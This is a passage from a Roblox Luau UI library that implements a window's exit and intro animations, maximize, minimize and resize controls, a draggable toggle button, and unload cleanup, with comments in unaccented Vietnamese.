			if onDone then task.defer(onDone) end
			return
		end
		local finished = false
		local function Done()
			if finished then return end
			finished = true
			if onDone then onDone() end
		end
		-- failsafe: du co loi gi trong animation thi van xoa UI
		task.delay(2.5, Done)

		local ok = pcall(function()
			local function Ctr(inst)
				local a, s = inst.AbsolutePosition, inst.AbsoluteSize
				local g = gui.AbsolutePosition
				return Vector2.new(a.X + s.X / 2 - g.X, a.Y + s.Y / 2 - g.Y)
			end

			-- khoa thao tac + dung cac animation dang chay
			if self._maxTween then self._maxTween:Cancel() end
			if self._flow then self._flow:_Cancel() end
			if self._shrinkConn then
				self._shrinkConn:Disconnect()
				self._shrinkConn = nil
			end
			pcall(function() toggle.Interactable = false end)
			pcall(function() Main.Interactable = false end)

			local winShown = Main.Visible and Main.GroupTransparency < 0.9
			local tcenter = Ctr(toggle)
			local center = winShown and Ctr(Main) or tcenter

			-- doi AnchorPoint cua toggle ve tam de keo ve tam UI ma khong bi nhay vi tri
			toggle.AnchorPoint = Vector2.new(0.5, 0.5)
			toggle.Position = UDim2.fromOffset(tcenter.X, tcenter.Y)

			-- PHA 1: UI thu nho theo tam, toggle bay ve tam
			local T1 = 0.55
			if winShown then
				local info = TweenInfo.new(T1, Enum.EasingStyle.Back, Enum.EasingDirection.In)
				local sc = uiScale.Scale
				NewTween(Main, info, { Size = UDim2.fromOffset(56 / sc, 56 / sc) }):Play()
				NewTween(self._corner, info, { CornerRadius = UDim.new(0, 28 / sc) }):Play()
			end
			TweenS(toggle, T1, Enum.EasingStyle.Quart, Enum.EasingDirection.InOut, {
				Position = UDim2.fromOffset(center.X, center.Y),
			})
			TweenS(toggleScale, T1, Enum.EasingStyle.Quad, Enum.EasingDirection.In, { Scale = 0.8 })

			-- PHA 2: PUM
			task.delay(T1 + 0.02, function()
				if not Main.Parent then return Done() end

				-- UI + toggle mo dan
				NewTween(Main, TweenInfo.new(0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
					GroupTransparency = 1,
				}):Play()
				TweenS(toggleScale, 0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Scale = 1.6 })
				task.delay(0.1, function()
					if not toggle.Parent then return end
					Tween(toggle, 0.3, { BackgroundTransparency = 1 })
					Tween(logo, 0.3, { ImageTransparency = 1 })
					for _, d in ipairs(toggle:GetDescendants()) do
						if d:IsA("UIStroke") then Tween(d, 0.3, { Transparency = 1 }) end
					end
				end)

				local function At(props)
					props.Parent = gui
					props.AnchorPoint = Vector2.new(0.5, 0.5)
					props.Position = UDim2.fromOffset(center.X, center.Y)
					props.BorderSizePixel = 0
					return props
				end

				if Library.FX then
				-- tia sang
				local flash = Create("Frame", At({
					Size = UDim2.fromOffset(24, 24), BackgroundColor3 = Color3.new(1, 1, 1),
					BackgroundTransparency = 0.05, ZIndex = 199,
				}), { Round() })
				TweenS(flash, 0.4, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
					Size = UDim2.fromOffset(200, 200), BackgroundTransparency = 1,
				})
				task.delay(0.45, function() SafeDestroy(flash) end)

				-- song xung kich
				for _, rc in ipairs({ { 440, 0.7, 0 }, { 300, 0.55, 0.08 } }) do
					task.delay(rc[3], function()
						if not gui.Parent then return end
						local ring = Create("Frame", At({
							Size = UDim2.fromOffset(30, 30), BackgroundTransparency = 1, ZIndex = 198,
						}), { Round(), Stroke(Theme.Accent, 3, 0.05) })
						TweenS(ring, rc[2], Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
							Size = UDim2.fromOffset(rc[1], rc[1]),
						})
						TweenS(ring:FindFirstChildOfClass("UIStroke"), rc[2], Enum.EasingStyle.Quad, Enum.EasingDirection.Out, {
							Transparency = 1,
						})
						task.delay(rc[2] + 0.05, function() SafeDestroy(ring) end)
					end)
				end

				-- hat tron bay ra tu tam
				local N = 28
				for i = 1, N do
					local ang = (i / N) * math.pi * 2 + (math.random() - 0.5) * 0.5
					local dist = math.random(90, 280)
					local sz = math.random(4, 10)
					local t = 0.5 + math.random() * 0.35
					local p = Create("Frame", At({
						Size = UDim2.fromOffset(sz, sz), ZIndex = 200,
						BackgroundColor3 = (i % 3 == 0) and Color3.new(1, 1, 1) or Theme.Accent,
					}), { Round() })
					TweenS(p, t, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
						Position = UDim2.fromOffset(center.X + math.cos(ang) * dist, center.Y + math.sin(ang) * dist),
					})
					task.delay(t * 0.35, function()
						if p.Parent then
							TweenS(p, t * 0.65, Enum.EasingStyle.Quad, Enum.EasingDirection.In, {
								BackgroundTransparency = 1, Size = UDim2.fromOffset(0, 0),
							})
						end
					end)
					task.delay(t + 0.1, function() SafeDestroy(p) end)
				end

				-- manh vach bay ra theo huong no
				for i = 1, 12 do
					local ang = (i / 12) * math.pi * 2 + (math.random() - 0.5) * 0.4
					local dist = math.random(140, 320)
					local t = 0.45 + math.random() * 0.25
					local sh = Create("Frame", At({
						Size = UDim2.fromOffset(18, 2), Rotation = math.deg(ang), ZIndex = 200,
						BackgroundColor3 = Theme.Accent,
					}), { Round() })
					TweenS(sh, t, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
						Position = UDim2.fromOffset(center.X + math.cos(ang) * dist, center.Y + math.sin(ang) * dist),
					})
					task.delay(t * 0.3, function()
						if sh.Parent then
							TweenS(sh, t * 0.7, Enum.EasingStyle.Quad, Enum.EasingDirection.In, {
								BackgroundTransparency = 1, Size = UDim2.fromOffset(4, 2),
							})
						end
					end)
					task.delay(t + 0.1, function() SafeDestroy(sh) end)
				end

				end
				-- cho hieu ung tan het roi moi xoa UI
				task.delay(Library.FX and 0.9 or 0.3, Done)
			end)
		end)
		if not ok then Done() end
	end

	-- MAXIMIZE / RESTORE
	local maxIconInner = maxIcon
	function Window:ToggleMaximize()
		if self.Max then
			self.Max = false
			local info = TweenInfo.new(0.25, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)
			if self._maxTween then self._maxTween:Cancel() end
			self._maxTween = NewTween(Main, info, {
				Size = self._savedSize,
				Position = self._savedPos,
			})
			self._maxTween:Play()
			for _, c in ipairs(maxIconInner:GetChildren()) do SafeDestroy(c) end
			DrawMaximize(maxIconInner, 10, Theme.Text)
		else
			self.Max = true
			self._savedSize = Main.Size
			self._savedPos = Main.Position
			local info = TweenInfo.new(0.25, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)
			if self._maxTween then self._maxTween:Cancel() end
			self._maxTween = NewTween(Main, info, {
				Size = UDim2.new(1 / uiScale.Scale, -16 / uiScale.Scale, 1 / uiScale.Scale, -16 / uiScale.Scale),
				Position = UDim2.fromScale(0.5, 0.5),
			})
			self._maxTween:Play()
			for _, c in ipairs(maxIconInner:GetChildren()) do SafeDestroy(c) end
			DrawRestore(maxIconInner, 8, Theme.Text)
		end
	end

	-- Keo title bar luc dang full size: vua thu nho ve size cu, vua bam theo con tro
	function Window:RestoreForDrag(pointer, onDone)
		if not self.Max then return end
		self.Max = false
		if self._maxTween then self._maxTween:Cancel() end
		for _, c in ipairs(maxIconInner:GetChildren()) do SafeDestroy(c) end
		DrawMaximize(maxIconInner, 10, Theme.Text)

		local ga, gp = gui.AbsoluteSize, gui.AbsolutePosition
		local fromSize, fromPos = Main.AbsoluteSize, Main.AbsolutePosition
		local ss = self._savedSize
		local sc = uiScale.Scale
		local toW = (ss.X.Scale * ga.X + ss.X.Offset) * sc
		local toH = (ss.Y.Scale * ga.Y + ss.Y.Offset) * sc
		-- giu nguyen vi tri con tro tren title bar theo ti le ngang
		local rx = fromSize.X > 0 and math.clamp((pointer.X - fromPos.X) / fromSize.X, 0, 1) or 0.5
		local yoff = math.clamp(pointer.Y - fromPos.Y, 0, TITLE_H)

		if self._shrinkConn then self._shrinkConn:Disconnect() end
		local t0, DUR = os.clock(), (Library.AnimOff and 0.0001 or 0.2)
		local conn
		conn = On(RunService.Heartbeat, function()
			if Library.Unloaded or not Main.Parent then
				conn:Disconnect()
				self._shrinkConn = nil
				return
			end
			local a = math.clamp((os.clock() - t0) / DUR, 0, 1)
			local e = 1 - (1 - a) ^ 3
			local w = fromSize.X + (toW - fromSize.X) * e
			local h = fromSize.Y + (toH - fromSize.Y) * e
			local pt = self._pointer or pointer
			Main.Size = UDim2.fromOffset(w / sc, h / sc)
			Main.Position = UDim2.fromOffset(pt.X - rx * w + w / 2 - gp.X, pt.Y - yoff + h / 2 - gp.Y)
			if a >= 1 then
				conn:Disconnect()
				self._shrinkConn = nil
				Main.Size = ss
				if onDone then onDone() end
			end
		end)
		self._shrinkConn = conn
	end

	Connect(maxBtn.MouseButton1Click, function() Window:ToggleMaximize() end)
	Connect(minBtn.MouseButton1Click, function() Window:Minimize() end)
	Connect(closeBtn.MouseButton1Click, function() Library:Unload() end)

	Connect(UIS.InputBegan, function(input)
		if input.UserInputType ~= Enum.UserInputType.Keyboard then return end
		if UIS:GetFocusedTextBox() then return end
		if (Library.BindCount or 0) > 0 then return end
		local key = Window.MinimizeKey
		if input.KeyCode == key or input.KeyCode.Name == key then
			Window:Minimize()
		end
	end)

	do
		local pressing, dragged, startPos2, startInput = false, false, nil, nil
		Connect(toggle.InputBegan, function(i)
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
				pressing, dragged, startPos2, startInput = true, false, toggle.Position, i.Position
				TweenS(toggleScale, 0.15, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Scale = 0.9 })
			end
		end)
		Connect(UIS.InputChanged, function(i)
			if not pressing then return end
			if i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch then
				local d = i.Position - startInput
				if dragged or d.Magnitude > 6 then
					dragged = true
					toggle.Position = UDim2.new(startPos2.X.Scale, startPos2.X.Offset + d.X, startPos2.Y.Scale, startPos2.Y.Offset + d.Y)
				end
			end
		end)
		Connect(UIS.InputEnded, function(i)
			if not pressing then return end
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
				pressing = false
				TweenS(toggleScale, 0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
				if not dragged then Window:Minimize() end
			end
		end)
	end

	----------------------------------------------------------------
	-- RESIZE GRIP (goc duoi phai)
	----------------------------------------------------------------
	local grip = Create("Frame", {
		Name = "ResizeGrip",
		Parent = Main,
		AnchorPoint = Vector2.new(1, 1),
		Position = UDim2.new(1, -2, 1, -2),
		Size = UDim2.fromOffset(18, 18),
		BackgroundTransparency = 1,
		ZIndex = 200,
	})
	for i = 1, 3 do
		Create("Frame", {
			Parent = grip,
			AnchorPoint = Vector2.new(1, 1),
			Position = UDim2.new(1, -2 - i * 3, 1, -2),
			Size = UDim2.fromOffset(2, i * 3 + 2),
			BackgroundColor3 = Theme.Text,
			BackgroundTransparency = 0.5,
			BorderSizePixel = 0,
			Rotation = -45,
		})
	end

	local resizing = false
	local resizeStart, startSize, startPos3

	Connect(grip.InputBegan, function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			if Window.Max then return end
			resizing = true
			resizeStart = i.Position
			startSize = Main.AbsoluteSize
			startPos3 = Main.AbsolutePosition
		end
	end)

	Connect(UIS.InputChanged, function(i)
		if not resizing then return end
		if i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch then
			local d = i.Position - resizeStart
			local sc = uiScale.Scale
			local newX = math.max(startSize.X + d.X, 420 * sc)
			local newY = math.max(startSize.Y + d.Y, 260 * sc)

			Main.Size = UDim2.fromOffset(newX / sc, newY / sc)

			local guiAbs = gui.AbsolutePosition
			local newCenterX = startPos3.X + newX / 2
			local newCenterY = startPos3.Y + newY / 2

			Main.Position = UDim2.new(
				0, newCenterX - guiAbs.X,
				0, newCenterY - guiAbs.Y
			)
		end
	end)

	Connect(UIS.InputEnded, function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			if resizing then
				resizing = false
				if not Window.Max then
					Window._savedSize = Main.Size
					Window._savedPos = Main.Position
				end
			end
		end
	end)

	Window._savedSize = Main.Size
	Window._savedPos = Main.Position

	----------------------------------------------------------------
	-- INTRO: UI tu an luc bat, toggle hien ra o tam UI roi bay ve pos cua no
	-- cfg.AutoHide mac dinh = true (UI tu an luc chay); dat AutoHide = false de UI hien san
	----------------------------------------------------------------
	local autoHide = cfg.AutoHide ~= false
	-- luon an UI + nut luc dau: man hinh credit chay truoc, xong moi hien UI (hoac chay intro neu AutoHide)
	Main.Visible = false
	toggle.Visible = false
	flow.Locked = true -- khoa Minimize/SetVisible trong luc credit / intro chay
	if autoHide then
		Window.Minimized = true
	end

	function Window:PlayIntro()
		if not autoHide or self._introPlayed then return end
		self._introPlayed = true
		if Library.AnimOff then
			pcall(function() toggle.Interactable = true end)
			toggle.Visible = true
			toggleScale.Scale = 1
			UpdateToggle(false)
			flow.Locked = false
			return
		end

		task.spawn(function()
			local function Dead()
				return Library.Unloaded or Library._exiting or not toggle.Parent
			end

			RunService.Heartbeat:Wait() -- doi layout tinh xong
			if Dead() then flow.Locked = false return end

			local ga = gui.AbsoluteSize
			-- tam UI (Main co AnchorPoint 0.5, 0.5)
			local mp = Main.Position
			local center = Vector2.new(mp.X.Scale * ga.X + mp.X.Offset, mp.Y.Scale * ga.Y + mp.Y.Offset)
			-- tam toggle o vi tri that cua no
			local homePos, homeAnchor = toggle.Position, toggle.AnchorPoint
			local home = Vector2.new(
				homePos.X.Scale * ga.X + homePos.X.Offset + TOGGLE_SIZE * (0.5 - homeAnchor.X),
				homePos.Y.Scale * ga.Y + homePos.Y.Offset + TOGGLE_SIZE * (0.5 - homeAnchor.Y)
			)

			pcall(function() toggle.Interactable = false end)
			toggle.AnchorPoint = Vector2.new(0.5, 0.5)
			toggle.Position = UDim2.fromOffset(center.X, center.Y)
			toggleScale.Scale = 0
			UpdateToggle(false)
			toggle.Visible = true

			-- PHA 1: toggle "pop" ra o tam UI + vong song
			TweenS(toggleScale, 0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1.2 })
			local ring = Create("Frame", {
				Parent = gui, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromOffset(center.X, center.Y),
				Size = UDim2.fromOffset(TOGGLE_SIZE, TOGGLE_SIZE), BackgroundTransparency = 1, BorderSizePixel = 0, ZIndex = 99,
			}, { Round(), Stroke(Theme.Accent, 2, 0.1) })
			TweenS(ring, 0.55, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
				Size = UDim2.fromOffset(TOGGLE_SIZE * 2.4, TOGGLE_SIZE * 2.4),
			})
			TweenS(ring:FindFirstChildOfClass("UIStroke"), 0.55, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 1 })
			task.delay(0.6, function() SafeDestroy(ring) end)

			task.wait(0.4)
			if Dead() then SafeDestroy(ring) flow.Locked = false return end
			TweenS(toggleScale, 0.15, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Scale = 1 })
			task.wait(0.15)
			if Dead() then flow.Locked = false return end

			-- PHA 2: bay tu tam UI ra pos cua toggle (kem giot nuoc theo sau)
			local T = 0.65
			for i = 1, 3 do
				Droplet(center, home, (i - 1) * 0.05, 0.45, math.random(10, 16), nil, true)
			end
			TweenS(toggle, T, Enum.EasingStyle.Quart, Enum.EasingDirection.InOut, {
				Position = UDim2.fromOffset(home.X, home.Y),
			})
			TweenS(toggleScale, T * 0.45, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Scale = 0.85 })
			task.delay(T * 0.45, function()
				if toggle.Parent and not Library._exiting then
					TweenS(toggleScale, T * 0.55, Enum.EasingStyle.Quad, Enum.EasingDirection.In, { Scale = 1 })
				end
			end)
			task.wait(T + 0.05)
			if Dead() then flow.Locked = false return end

			-- ha canh: tra lai AnchorPoint / Position goc de keo-tha van chay nhu cu
			toggle.AnchorPoint = homeAnchor
			toggle.Position = homePos
			pcall(function() toggle.Interactable = true end)
			RunService.Heartbeat:Wait() -- cho AbsolutePosition cap nhat roi moi ripple
			if Dead() then flow.Locked = false return end
			flow:_Pulse(1.2)
			flow:_Ripple()
			flow.Locked = false
		end)
	end

	task.defer(function()
		PlayCredit(gui, TOGGLE_IMAGE, function()
			if Library.Unloaded or Library._exiting or not Main.Parent then
				flow.Locked = false
				return
			end
			if autoHide then
				Window:PlayIntro()
			else
				Main.GroupTransparency = 1
				Main.Visible = true
				toggle.Visible = true
				Tween(Main, 0.4, { GroupTransparency = 0 })
				flow.Locked = false
			end
		end)
	end)

	table.insert(Library, Window)
	return Window
end

-- Unload(): chay hieu ung thoat roi xoa UI. Unload(true): xoa ngay, khong hieu ung
function Library:Unload(instant)
	if self.Unloaded or self._exiting then return end
	if SavePending then self:SaveConfig() end
	local W = self[1]
	if instant or not W or not W.PlayExit or not Gui or not Gui.Parent or not W.Main or not W.Main.Parent then
		return self:_FinalUnload()
	end
	self._exiting = true
	local ok = pcall(function()
		W:PlayExit(function() Library:_FinalUnload() end)
	end)
	if not ok then self:_FinalUnload() end
end

function Library:_FinalUnload()
	if self.Unloaded then return end
	if SavePending then self:SaveConfig() end
	self._exiting = false
	self.Unloaded = true
	for _, c in ipairs(Connections) do pcall(function() c:Disconnect() end) end
	table.clear(Registry)
	if Library._GlassDestroy then pcall(Library._GlassDestroy) end
	if Gui then SafeDestroy(Gui) end
	for i = #self, 1, -1 do
		self[i] = nil
	end
end

return Library
